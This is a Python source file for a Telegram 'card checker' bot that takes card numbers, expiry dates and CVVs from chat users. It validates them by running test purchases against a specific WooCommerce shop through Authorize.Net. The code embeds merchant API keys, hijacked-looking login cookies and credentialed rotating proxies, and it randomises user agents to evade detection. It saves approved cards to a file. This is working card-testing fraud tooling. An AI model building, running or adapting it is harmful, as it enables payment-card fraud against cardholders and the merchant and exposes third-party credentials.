#!/usr/bin/env python3
"""
Authorize.Net Gateway Telegram Checker Bot
Credits: @Eleosvanberg
Gateway: Authorize.Net
"""

import re
import json
import time
import random
import os
import requests
import uuid
from urllib.parse import parse_qs, urlparse
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
import logging

# ==================== BOT CONFIGURATION ====================
# CHANGE THIS TO YOUR BOT TOKEN FROM @BotFather
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"

# AUTHORIZED USER IDS (Leave empty [] to allow all users, or add user IDs like [123456789, 987654321])
AUTHORIZED_USERS = []  # Example: [123456789, 987654321]

# Admin User IDs (can manage bot settings)
ADMIN_USERS = []  # Example: [123456789]

# Gateway Configuration
GATE = 'Authorize.Net'
CREDITS = "@Eleosvanberg"

# ==================== AUTHORIZE.NET CONFIGURATION ====================
# Authorize.Net Merchant Credentials - UPDATE THESE
AUTHORIZE_NET_API_LOGIN = '6mZBDhzx95aq'
AUTHORIZE_NET_CLIENT_KEY = '3b8EBYh2mQ9bZY4mPJvUqWs7D8ut6G2w84yjEfp8ZWSTymb838f3K5QbmZJq3hmx'

# Authorize.Net Cookies - UPDATE WHEN EXPIRED
AUTHORIZE_COOKIES = {
    'wordpress_logged_in_d92568211e234f8fb43f31b7c9defc77': 'geto%7C1765660176%7ClzmgOK51fzNwTnf3u6qfj9iY4J16e1G510jgCYE2CAh%7C77669d1366f7d0eee8b0de1b07ebe688d6ca4c55ed2ba51c22b49efbcad8dab7',
    'woocommerce_items_in_cart': '1',
    'wp_woocommerce_session_d92568211e234f8fb43f31b7c9defc77': '443%7C%7C1764623446%7C%7C1764619846%7C%7C2f764b2f063e41575afd555f965729c8',
    'woocommerce_cart_hash': 'ed9a2e475409eba9e123e012973fb774',
}

# Authorize.Net Nonce - UPDATE WHEN EXPIRED
AUTHORIZE_NONCE_VALUE = '6ee722249b'

# Proxy Configuration - Rotating proxies for requests
PROXIES_LIST = [
    {
        'http': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080',
        'https': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080'
    },
    {
        'http': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080',
        'https': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080'
    },
    {
        'http': 'http://pCMUNnNhZWMtrAbO:miJQyLP8hKJK5Ljn@geo.g-w.info:10080',
        'https': 'http://pCMUNnNhZWMtrAbO:miJQyLP8hKJK5Ljn@geo.g-w.info:10080'
    },
    {
        'http': 'http://hBBX9QHF0J8wI5o4:ailicyJ2D1Jen2aH@geo.g-w.info:10080',
        'https': 'http://hBBX9QHF0J8wI5o4:ailicyJ2D1Jen2aH@geo.g-w.info:10080'
    },
    {
        'http': 'http://E8c08jvgd1T3fzMS:cohkzU4yNrfGXXHc@geo.g-w.info:10080',
        'https': 'http://E8c08jvgd1T3fzMS:cohkzU4yNrfGXXHc@geo.g-w.info:10080'
    }
]

# Set to True to use proxies, False to disable
USE_PROXIES = True

# Retry configuration
MAX_RETRIES = 3
WAIT_TIME = 20  # seconds

# Setup logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Statistics
user_stats = {}


def gen_random_user_agent():
    """Generate a random User-Agent string"""
    platforms = ['Windows NT 10.0', 'Windows NT 11.0', 'Macintosh']
    chrome_versions = [f'{random.randint(120, 142)}.0.{random.randint(0, 9999)}.{random.randint(0, 999)}' for _ in range(3)]
    
    platform = random.choice(platforms)
    chrome_version = random.choice(chrome_versions)
    
    return f'Mozilla/5.0 ({platform}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version} Safari/537.36'


def get_random_proxy():
    """Get a random proxy from the proxy list"""
    if USE_PROXIES and PROXIES_LIST:
        proxy = random.choice(PROXIES_LIST)
        logger.info(f"Using proxy: {proxy['http'].split('@')[1]}")
        return proxy
    return None


def parse_card_info(lista):
    """Parse card information from input string"""
    # Extract all digit sequences
    matches = re.findall(r'(\d+)', lista)
    
    if len(matches) >= 4:
        cc = matches[0]
        mes = matches[1].zfill(2)  # Ensure 2 digits for month
        ano = matches[2]
        cvv = matches[3]
        
        # Handle 2-digit year
        if len(ano) == 2:
            ano = '20' + ano
        
        return cc, mes, ano, cvv
    
    return None, None, None, None


def check_card(lista):
    """Check card using Authorize.Net gateway"""
    # Parse card info
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": "Invalid card format",
            "Took": "0.0",
            "Retries": 0
        }
    
    retry_count = 0
    start_time = time.time()
    
    # Step 1: Get Authorize.Net payment nonce
    logger.info(f"Getting Authorize.Net nonce for card: {cc[:6]}...{cc[-4:]}")
    
    # Generate token ID
    token_id = str(uuid.uuid4())
    
    # Format expiry date
    expiry_date = f"{mes}{ano}"
    
    headers = {
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.7',
        'Connection': 'keep-alive',
        'Content-Type': 'application/json; charset=UTF-8',
        'Origin': 'https://libik.com',
        'Referer': 'https://libik.com/',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'cross-site',
        'Sec-GPC': '1',
        'User-Agent': gen_random_user_agent(),
        'sec-ch-ua': '"Chromium";v="142", "Brave";v="142", "Not_A Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
    }
    
    json_data = {
        'securePaymentContainerRequest': {
            'merchantAuthentication': {
                'name': AUTHORIZE_NET_API_LOGIN,
                'clientKey': AUTHORIZE_NET_CLIENT_KEY,
            },
            'data': {
                'type': 'TOKEN',
                'id': token_id,
                'token': {
                    'cardNumber': cc,
                    'expirationDate': expiry_date,
                    'cardCode': cvv,
                },
            },
        },
    }
    
    try:
        proxy = get_random_proxy()
        
        # Step 1: Get payment nonce from Authorize.Net
        response = requests.post(
            'https://api2.authorize.net/xml/v1/request.api',
            headers=headers,
            json=json_data,
            proxies=proxy,
            timeout=30
        )
        
        result = response.json()
        
        # Check for nonce in response
        if 'opaqueData' in result and 'dataValue' in result['opaqueData']:
            nonce = result['opaqueData']['dataValue']
            logger.info(f"Got Authorize.Net nonce: {nonce[:20]}...")
        else:
            # Check for error messages
            if 'messages' in result:
                error_msg = result['messages']['message'][0]['text'] if 'message' in result['messages'] else 'Unknown error'
                return {
                    "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                    "Response": f"Tokenization failed: {error_msg}",
                    "Took": f"{time.time() - start_time:.1f}",
                    "Retries": retry_count
                }
            
            nonce = result.get('opaqueData', {}).get('dataDescriptor', '')
            if not nonce:
                return {
                    "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                    "Response": "Failed to get payment nonce",
                    "Took": f"{time.time() - start_time:.1f}",
                    "Retries": retry_count
                }
        
        # Step 2: Submit to WooCommerce checkout
        checkout_headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'en-US,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://libik.com',
            'priority': 'u=1, i',
            'referer': 'https://libik.com/checkout-2/',
            'sec-ch-ua': '"Chromium";v="142", "Brave";v="142", "Not_A Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'sec-gpc': '1',
            'user-agent': gen_random_user_agent(),
            'x-requested-with': 'XMLHttpRequest',
        }
        
        params = {
            'wc-ajax': 'checkout',
        }
        
        data = {
            'billing_first_name': 'John',
            'billing_last_name': 'Doe',
            'billing_company': '',
            'billing_country': 'US',
            'billing_address_1': 'New York',
            'billing_address_2': '',
            'billing_city': 'New York',
            'billing_state': 'NY',
            'billing_postcode': '10080',
            'billing_phone': '+18940854710',
            'billing_email': 'test@example.com',
            'order_comments': '',
            'payment_method': 'authorize_net_cim_credit_card',
            'wc-authorize-net-cim-credit-card-payment-token': '',
            'wc-authorize-net-cim-credit-card-expiry': f'{mes} / {ano[2:]}',
            'wc-authorize-net-cim-credit-card-payment-nonce': nonce,
            'wc-authorize-net-cim-credit-card-payment-descriptor': 'COMMON.ACCEPT.INAPP.PAYMENT',
            'wc-authorize-net-cim-credit-card-last-four': cc[-4:],
            'wc-authorize-net-cim-credit-card-card-type': 'visa',
            'woocommerce-process-checkout-nonce': AUTHORIZE_NONCE_VALUE,
            '_wp_http_referer': '/?wc-ajax=update_order_review',
        }
        
        response = requests.post(
            'https://libik.com/',
            params=params,
            cookies=AUTHORIZE_COOKIES,
            headers=checkout_headers,
            data=data,
            proxies=proxy,
            timeout=30
        )
        
        result_text = response.text
        total_time = time.time() - start_time
        
        # Analyze response
        try:
            result_json = response.json()
            
            if result_json.get('result') == 'success':
                # Save to file
                with open('Authorize_Net.txt', 'a') as f:
                    f.write(lista + '\n')
                
                return {
                    "Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅",
                    "Response": "Approved - Payment Successful",
                    "Took": f"{total_time:.1f}",
                    "Retries": retry_count
                }
            
            # Check for error messages
            if 'messages' in result_json:
                error_msg = result_json['messages']
                if isinstance(error_msg, list) and len(error_msg) > 0:
                    error_msg = error_msg[0]
                
                return {
                    "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                    "Response": str(error_msg)[:100],
                    "Took": f"{total_time:.1f}",
                    "Retries": retry_count
                }
        
        except:
            pass
        
        # Check text response for common errors
        if "insufficient" in result_text.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Insufficient Funds",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        elif "declined" in result_text.lower() or "card_declined" in result_text.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Card Declined",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        elif "expired" in result_text.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Expired Card",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        elif "invalid" in result_text.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Invalid Card",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        else:
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Card Declined",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
    
    except Exception as e:
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": f"Request Error: {str(e)}",
            "Took": f"{time.time() - start_time:.1f}",
            "Retries": retry_count
        }


# ==================== TELEGRAM BOT HANDLERS ====================

def is_authorized(user_id):
    """Check if user is authorized to use the bot"""
    if not AUTHORIZED_USERS:  # If list is empty, allow all users
        return True
    return user_id in AUTHORIZED_USERS or user_id in ADMIN_USERS


def is_admin(user_id):
    """Check if user is admin"""
    return user_id in ADMIN_USERS


def update_stats(user_id, status):
    """Update user statistics"""
    if user_id not in user_stats:
        user_stats[user_id] = {"total": 0, "approved": 0, "declined": 0}
    
    user_stats[user_id]["total"] += 1
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in status:
        user_stats[user_id]["approved"] += 1
    else:
        user_stats[user_id]["declined"] += 1


async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    user = update.effective_user
    user_id = user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text(
            "❌ <b>Unauthorized Access</b>\n\n"
            "You are not authorized to use this bot.\n"
            "Contact the admin for access.",
            parse_mode='HTML'
        )
        return
    
    welcome_message = (
        f"👋 <b>Welcome {user.first_name}!</b>\n\n"
        f"🔐 <b>Gateway:</b> {GATE}\n"
        f"👨‍💻 <b>Credits:</b> {CREDITS}\n\n"
        f"📝 <b>How to use:</b>\n"
        f"• Send card in format: <code>CC|MM|YY|CVV</code>\n"
        f"• Or use: <code>/check CC|MM|YY|CVV</code>\n\n"
        f"📊 <b>Commands:</b>\n"
        f"• /check - Check a card\n"
        f"• /stats - View your statistics\n"
        f"• /help - Show help message\n\n"
        f"⚡ <b>Status:</b> Online & Ready!"
    )
    
    await update.message.reply_text(welcome_message, parse_mode='HTML')


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /help command"""
    help_text = (
        "📚 <b>Bot Help Guide</b>\n\n"
        "🔹 <b>Card Format:</b>\n"
        "<code>4532015112830366|12|2025|123</code>\n"
        "<code>5425233430109903|06|2026|456</code>\n\n"
        "🔹 <b>Supported Formats:</b>\n"
        "• CC|MM|YYYY|CVV\n"
        "• CC|MM|YY|CVV\n"
        "• CC MM YYYY CVV\n"
        "• CC/MM/YYYY/CVV\n\n"
        "🔹 <b>Commands:</b>\n"
        "• /start - Start the bot\n"
        "• /check [card] - Check a card\n"
        "• /stats - View statistics\n"
        "• /help - This message\n\n"
        f"💳 <b>Gateway:</b> {GATE}\n"
        f"👨‍💻 <b>Credits:</b> {CREDITS}"
    )
    
    await update.message.reply_text(help_text, parse_mode='HTML')


async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stats command"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    stats = user_stats.get(user_id, {"total": 0, "approved": 0, "declined": 0})
    
    stats_message = (
        "📊 <b>Your Statistics</b>\n\n"
        f"✅ <b>Approved:</b> {stats['approved']}\n"
        f"❌ <b>Declined:</b> {stats['declined']}\n"
        f"📈 <b>Total Checked:</b> {stats['total']}\n\n"
        f"🎯 <b>Success Rate:</b> {(stats['approved']/stats['total']*100 if stats['total'] > 0 else 0):.1f}%"
    )
    
    await update.message.reply_text(stats_message, parse_mode='HTML')


async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /check command"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    # Get card info from command arguments
    if context.args:
        lista = ' '.join(context.args)
    else:
        await update.message.reply_text(
            "❌ <b>Invalid Format</b>\n\n"
            "Usage: <code>/check CC|MM|YY|CVV</code>\n"
            "Example: <code>/check 4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    await process_card_check(update, lista, user_id)


async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle regular text messages (card input)"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    lista = update.message.text.strip()
    
    # Check if message looks like a card
    if re.search(r'\d{13,19}', lista):
        await process_card_check(update, lista, user_id)
    else:
        await update.message.reply_text(
            "❓ <b>Invalid Input</b>\n\n"
            "Please send a valid card in format:\n"
            "<code>CC|MM|YY|CVV</code>\n\n"
            "Or use /help for more information.",
            parse_mode='HTML'
        )


async def process_card_check(update: Update, lista: str, user_id: int):
    """Process card checking and send formatted response"""
    # Parse card info first to validate
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        await update.message.reply_text(
            "❌ <b>Invalid Card Format</b>\n\n"
            "Please use format: <code>CC|MM|YY|CVV</code>\n"
            "Example: <code>4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    # Send checking message
    checking_msg = await update.message.reply_text(
        f"🔄 <b>Checking Card...</b>\n\n"
        f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n"
        f"🔐 <b>Gateway:</b> {GATE}\n\n"
        f"⏳ Please wait...",
        parse_mode='HTML'
    )
    
    # Check the card
    result = check_card(lista)
    
    # Update statistics
    update_stats(user_id, result["Status"])
    
    # Format response message
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in result["Status"]:
        response_message = (
            f"✅ <b>APPROVED</b> ✅\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"🔄 <b>Retries:</b> {result['Retries']}\n"
            f"🔐 <b>Gateway:</b> {GATE}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}\n\n"
            f"💾 <b>Saved to:</b> Authorize_Net.txt"
        )
    else:
        response_message = (
            f"❌ <b>DECLINED</b> ❌\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"🔄 <b>Retries:</b> {result['Retries']}\n"
            f"🔐 <b>Gateway:</b> {GATE}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}"
        )
    
    # Edit the checking message with result
    await checking_msg.edit_text(response_message, parse_mode='HTML')


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle errors"""
    logger.error(f"Update {update} caused error {context.error}")
    
    if update and update.effective_message:
        await update.effective_message.reply_text(
            "❌ <b>An error occurred!</b>\n\n"
            "Please try again later or contact admin.",
            parse_mode='HTML'
        )


def main():
    """Main entry point - Start the Telegram bot"""
    # Disable SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    # Check if bot token is set
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("❌ ERROR: Please set your BOT_TOKEN in the script!")
        print("Get your token from @BotFather on Telegram")
        return
    
    print("🤖 Starting Authorize.Net Checker Bot...")
    print(f"🔐 Gateway: {GATE}")
    print(f"👨‍💻 Credits: {CREDITS}")
    print("⏳ Initializing...\n")
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("check", check_command))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    # Add error handler
    application.add_error_handler(error_handler)
    
    # Start the bot
    print("✅ Bot started successfully!")
    print("🚀 Bot is now running... Press Ctrl+C to stop.\n")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
